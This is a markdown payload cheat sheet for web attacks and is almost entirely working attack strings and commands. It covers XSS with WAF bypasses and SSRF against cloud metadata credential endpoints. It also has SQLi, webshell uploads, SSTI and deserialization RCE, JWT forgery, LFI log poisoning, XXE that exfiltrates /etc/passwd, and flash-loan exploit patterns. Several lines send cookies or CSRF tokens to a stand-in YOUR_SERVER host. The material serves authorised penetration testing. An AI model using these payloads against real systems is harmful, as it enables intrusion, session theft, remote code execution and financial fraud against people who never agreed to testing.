# Payload Reference

## XSS Payloads

### Basic
```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
"><script>alert(1)</script>
```

### WAF Bypass
```
<details open ontoggle=alert(1)>
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>
<iframe srcdoc="<script>alert(1)</script>">
<math><mtext><table><mglyph><style><!--</style><img src onerror=alert(1)>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
```

### Context-Specific
```
# In attribute: " onmouseover="alert(1)" x="
# In JS string: ';alert(1)//
# In template: {{constructor.constructor('alert(1)')()}}
# In URL/href: javascript:alert(1)
# In SVG: <svg onload="alert(1)">
```

### Impact Proof (not alert)
```javascript
fetch('https://YOUR_SERVER/?c='+document.cookie)
new Image().src='https://YOUR_SERVER/?t='+document.querySelector('[name=csrf]').value
```

## SSRF Payloads

### Internal Targets
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/computeMetadata/v1/
http://169.254.169.254/metadata/v1/
```

### IP Bypass
```
http://127.0.0.1 → http://0x7f000001 → http://2130706433
http://017700000001 (octal)
http://[::ffff:169.254.169.254] (IPv6)
http://localtest.me (DNS → 127.0.0.1)
```

## SQLi Payloads

### Detection
```
' OR '1'='1
" OR "1"="1
' OR 1=1--
' UNION SELECT NULL--
' AND SLEEP(5)--
```

### Error-Based
```
' AND 1=CONVERT(int,(SELECT @@version))--
' AND extractvalue(1,concat(0x7e,(SELECT version())))--
```

## IDOR Payloads

### ID Manipulation
```
/api/users/YOUR_ID → /api/users/OTHER_ID
/api/users/100 → /api/users/101, /api/users/99, /api/users/0
UUID: try sequential, predictable, or null UUID
GraphQL: { node(id: "base64_encoded_id") { ... on User { email } } }
```

### Method Variation
```
GET /api/resource/123 → 403
PUT /api/resource/123 → 200 (method not checked)
DELETE /api/resource/123 → 200
PATCH /api/resource/123 → 200
```

### Version Downgrade
```
/api/v2/resource/123 → 403 (has auth)
/api/v1/resource/123 → 200 (old version missing auth)
```

## OAuth Payloads

### redirect_uri Bypass
```
redirect_uri=https://evil.com
redirect_uri=https://target.com.evil.com
redirect_uri=https://target.com@evil.com
redirect_uri=https://target.com%23@evil.com
redirect_uri=https://target.com/callback/../redirect?to=evil.com
redirect_uri=https://target.com/callback%2f..%2fredirect%3fto%3devil.com
```

## File Upload Payloads

### Extension Bypass
```
shell.php → shell.php.jpg → shell.pHp → shell.php%00.jpg
shell.php;.jpg → shell.php. → shell.php::$DATA
```

### Content-Type Bypass
```
Content-Type: image/png (with PHP content)
Magic bytes: GIF89a<?php system($_GET['c']); ?>
SVG XSS: <svg onload="alert(1)">
```

## Race Condition
```bash
# 20 parallel requests:
seq 1 20 | xargs -P 20 -I {} curl -s "https://target/api/apply-coupon" \
  -H "Authorization: Bearer TOKEN" -d '{"code":"DISCOUNT50"}'

# With timing via turbo-intruder or curl multi:
for i in $(seq 1 50); do
  curl -s "https://target/api/transfer" \
    -H "Authorization: Bearer TOKEN" \
    -d '{"amount":100,"to":"attacker"}' &
done; wait
```

## SSTI (Server-Side Template Injection)

### Jinja2 (Python/Flask)
```python
# Detection
{{7*7}}  # Returns 49
{{config}}  # Dumps Flask config

# RCE
{{''.__class__.__mro__[1].__subclasses__()[X]('whoami',shell=True,stdout=-1).communicate()[0].strip()}}

# Via config globals
{{config.__class__.__init__.__globals__['os'].popen('cat /flag').read()}}

# Filter bypass (dot blocked)
{%for c in [].__class__.__base__.__subclasses__()%}
{%if c.__name__=='catch_warnings'%}
{{c()._module.__builtins__['__import__']('os').popen('id').read()}}
{%endif%}
{%endfor%}

# Attribute access without dot
{{request['__class__']['__mro__'][1]}}
{{request|attr('__class__')}}
```

### Twig (PHP)
```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

### EJS (Node.js)
```
<%= process.mainModule.require('child_process').execSync('id') %>
```

### Velocity (Java)
```
#set($x='')##
#set($rt = $x.class.forName('java.lang.Runtime'))##
#set($chr = $x.class.forName('java.lang.Character'))##
#set($str = $x.class.forName('java.lang.String'))##
$rt.getRuntime().exec('id')
```

## Deserialization

### Python Pickle
```python
import pickle, base64, os
class RCE:
    def __reduce__(self):
        return (os.system, ('cat /flag',))
base64.b64encode(pickle.dumps(RCE()))
```

### PHP Unserialize
```php
O:8:"ClassName":1:{s:4:"prop";s:6:"system";}
# If __destruct or __wakeup calls user-controlled method
```

### Java
```bash
# Generate with ysoserial
java -jar ysoserial.jar CommonsCollections1 'id' | base64
```

### Node.js node-serialize
```javascript
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}
```

## JWT Attacks

### alg:none
```
# Header: {"alg":"none","typ":"JWT"}
# Base64: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
# Payload: eyJ1c2VyIjoiYWRtaW4ifQ
# Signature: (empty)
# Token: header.payload.
```

### RS256→HS256 Key Confusion
```bash
# Use the PUBLIC key as HMAC secret (sign with RS256 public key as HS256)
python3 -c "
import jwt
public_key = open('public.pem').read()
token = jwt.encode({'user':'admin'}, public_key, algorithm='HS256')
print(token)
"
```

### Weak Secret Brute Force
```bash
hashcat -a 0 -m 16500 jwt.txt wordlist.txt
# Or: jwt-cracker <token> -d 6  # brute force up to 6 chars
```

## LFI / Path Traversal

### PHP Wrappers
```
php://filter/convert.base64-encode/resource=index.php
php://input  (POST body as code)
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==
expect://id
```

### Log Poisoning → RCE
```bash
# 1. Inject PHP in User-Agent header
curl -H "User-Agent: <?php system(\$_GET['c']); ?>" https://target/
# 2. Include the log file
curl "https://target/page?file=../../../../var/log/apache2/access.log&c=id"
```

### Bypass Filters
```
../ → ....// (recursive strip)
../ → ..%2f → %2e%2e%2f → %2e%2e/
../ → ..;/ (Tomcat/Spring)
```

## Prototype Pollution (Node.js)

### Detection
```json
{"__proto__": {"polluted": true}}
{"constructor": {"prototype": {"polluted": true}}}
```

### Escalation to RCE
```json
// If target uses child_process.fork/spawn with shell:true
{"__proto__": {"shell": "/proc/self/exe", "NODE_OPTIONS": "--require /proc/self/environ"}}
// Or via EJS template:
{"__proto__": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');//"}}
```

## NoSQL Injection (MongoDB)

### Auth Bypass
```json
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": "admin", "password": {"$gt": ""}}
```

### Data Extraction
```json
{"username": "admin", "password": {"$regex": "^a"}}
{"username": "admin", "password": {"$regex": "^ab"}}
// Iterate character by character
```

## DeFi / Smart Contract Attacks

### Reentrancy
```solidity
// Attack contract calls back into vulnerable withdraw before balance update
receive() external payable {
    if (address(target).balance >= amount) {
        target.withdraw(amount);
    }
}
```

### Flash Loan Pattern
```solidity
function attack() external {
    flashLoanProvider.borrow(1000000 ether, address(this));
}
function executeOperation(uint amount) external {
    target.swap(amount);    // Manipulate price
    target.arbitrage();     // Profit
    token.transfer(msg.sender, amount + fee);  // Repay
}
```

### Oracle Manipulation
```solidity
// If oracle uses spot price from AMM:
// 1. Flash borrow large amount
// 2. Swap to move price
// 3. Interact with protocol at manipulated price
// 4. Swap back and repay
```

## GraphQL Alias Batching (Rate Limit Bypass)

```graphql
# 10 OTP attempts in 1 request:
mutation BatchBrute {
  a1: verifyOtp(token: "000001") { success }
  a2: verifyOtp(token: "000002") { success }
  a3: verifyOtp(token: "000003") { success }
  a4: verifyOtp(token: "000004") { success }
  a5: verifyOtp(token: "000005") { success }
  a6: verifyOtp(token: "000006") { success }
  a7: verifyOtp(token: "000007") { success }
  a8: verifyOtp(token: "000008") { success }
  a9: verifyOtp(token: "000009") { success }
  a10: verifyOtp(token: "000010") { success }
}

# 10 login attempts in 1 request:
mutation BatchLogin {
  a1: login(username: "admin", password: "pass1") { token }
  a2: login(username: "admin", password: "pass2") { token }
  a3: login(username: "admin", password: "pass3") { token }
}
```

## GraphQL Auth Bypass Testing

```bash
# Test mutation without auth:
curl -X POST target/graphql -H "Content-Type: application/json" \
  -d '{"query":"mutation { logout(userName: \"admin\") { success } }"}'

# Test with fake auth (should get same response if no middleware):
curl -X POST target/graphql -H "Content-Type: application/json" \
  -H "Authorization: Bearer invalidtoken123" \
  -d '{"query":"mutation { logout(userName: \"admin\") { success } }"}'

# Clairvoyance (schema recon without introspection):
curl -X POST target/graphql -H "Content-Type: application/json" \
  -d '{"query":"{ usr }"}'
# Response: "Did you mean \"user\"?"
```

## SAML Payloads

```bash
# SAML signing oracle test:
curl -X POST 'https://target.com/saml/sso' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'status={"primaryCode":"urn:oasis:names:tc:SAML:2.0:status:Success"}'

# Empty body (trigger stack trace):
curl -X POST 'https://target.com/saml/sso' \
  -H 'Content-Type: application/x-www-form-urlencoded' -d ''

# SAML ACS endpoint test:
curl -X POST 'https://target.com/_hcms/mem/saml/acs' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "SAMLResponse=<base64-encoded-assertion>"
```

## gRPC Method Enumeration

```bash
# Enumerate gRPC methods via Envoy error messages:
for resource in accounts users orders holdings portfolios wallets transactions currencies; do
  echo -n "$resource: "
  curl -s "https://target.com/v1/${resource}/" | grep -oP 'method = /[^"]+' || echo "no leak"
done

# Test non-v1 paths (may bypass RBAC):
for resource in accounts users orders holdings; do
  echo -n "non-v1 $resource: "
  curl -s -o /dev/null -w "%{http_code}" "https://target.com/${resource}/"
done
```

## OAuth Code Leakage Detection

```bash
# Check for analytics on callback page:
curl -s "https://target.com/callback?code=test&state=test" | \
  grep -oiE 'gtag|G-[A-Z0-9]+|ga4|logrocket|lrkt|segment|amplitude|mixpanel|heap' | sort -u

# PKCE enforcement check:
curl -X POST "https://auth.target.com/token" \
  -d "grant_type=authorization_code&code=fake&client_id=CLIENT_ID&redirect_uri=REDIRECT"
# invalid_grant = PKCE NOT enforced
# invalid_request = PKCE enforced

# Public client check:
curl -X POST "https://auth.target.com/token" \
  -d "grant_type=authorization_code&code=fake&client_id=CLIENT_ID"
# invalid_grant = public client (no secret needed)
# invalid_client = confidential client
```

## XSS WAF-Specific Bypass Payloads

```html
<!-- CloudFlare -->
<svg onload=alert&#0000000040document.cookie)>
<svg/oNLY%3d1/**/On+ONLoaD%3dco\u006efirm%26%23x28%3b%26%23x29%3b>
<Svg Only=1 OnLoad=confirm(atob("Q2xvdWRmbGFyZSBCeXBhc3NLZCA6KQ=="))>

<!-- CloudFront -->
<details/open/ontoggle=confirm('XSS')>
">%0D%0A%0D%0A<x '="foo"><x foo='><img src=x onerror=javascript:alert(1)//>

<!-- ModSecurity -->
<svg onload='new Function*["Y000!"].find(al\u0065rt)*'>

<!-- Imperva -->
<details x=xxxxxxxx 2 Open ontoggle=k&#x0000000000061;alert&#x000000028;origin&#x000029;>

<!-- Shadow DOM isolation (evades DOM scanners) -->
<div id="x"><script>
document.getElementById('x').attachShadow({mode:'closed'}).innerHTML=
'<img src=x onerror=fetch("https://YOUR_SERVER/?c="+document.cookie)>';
</script></div>

<!-- dialog vector (less filtered than script/img) -->
<dialog open onclose="fetch('https://YOUR_SERVER/?c='+document.cookie)">

<!-- Comment injection bypass -->
e/**/v/**/a/**/l(document./**/cookie)
```

## DOM XSS Sources and Sinks

```
Sources (where input enters):
  document.url, document.documentURI, document.baseURI, document.referrer
  location, location.href, location.search, location.hash, location.pathname
  window.name, window.referrer

Sinks (where input executes):
  element.innerHTML, element.outerHTML
  eval(), setTimeout(), setInterval()
  document.write(), document.writeln()
  jQuery: $(), .html(), .append()
  Angular: bypassSecurityTrustHtml()
  React: dangerouslySetInnerHTML
```

## XXE Advanced Payloads

```xml
<!-- Basic file read -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<test>&xxe;</test>

<!-- Blind XXE via OOB (parameter entity) -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://YOUR_SERVER/evil.dtd"> %xxe;]>
<test></test>

<!-- evil.dtd hosted on YOUR_SERVER: -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://YOUR_SERVER/?p=%file;'>">
%eval;
%exfiltrate;

<!-- Error-based exfiltration (no OOB needed) -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///null/%file;'>">
%eval;
%error;

<!-- XInclude (when you can't control DOCTYPE) -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>

<!-- File upload XXE via SVG -->
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg">
<text font-size="16" x="0" y="16">&xxe;</text></svg>

<!-- XXE via DOCX/XLSX (modify [Content_Types].xml inside the zip) -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>

<!-- Local DTD repurposing (when OOB is blocked) -->
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///null/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```

## XSS Recon One-Liners

```bash
# URLs with parameters (XSS candidates):
echo "target.com" | gau | grep "=" | uro | tee param_urls.txt

# XSS-specific filtered URLs:
echo "target.com" | gau | gf xss | uro | tee xss_candidates.txt

# Full pipeline with reflection checking:
echo "target.com" | gau | gf xss | uro | Gxss | kxss | tee xss_output.txt

# Instant reflection test:
echo "target.com" | gau | grep '=' | qsreplace '"><script>alert(1)</script>' | \
  while read host; do curl -s --path-as-is --insecure "$host" | \
  grep -qs "<script>alert(1)</script>" && echo "VULN: $host"; done

# JS variable extraction (hidden XSS vectors):
echo "target.com" | gau | egrep -i "\.js$" | egrep -v "\.json" | \
  while read url; do curl -s "$url" | grep -Eo "var [a-zA-Z0-9_]+" | \
  sed "s/var /${url}?/g"; done

# Subdomains + params combo:
subfinder -d target.com -silent | gau | grep "=" | uro | tee full_surface.txt
```
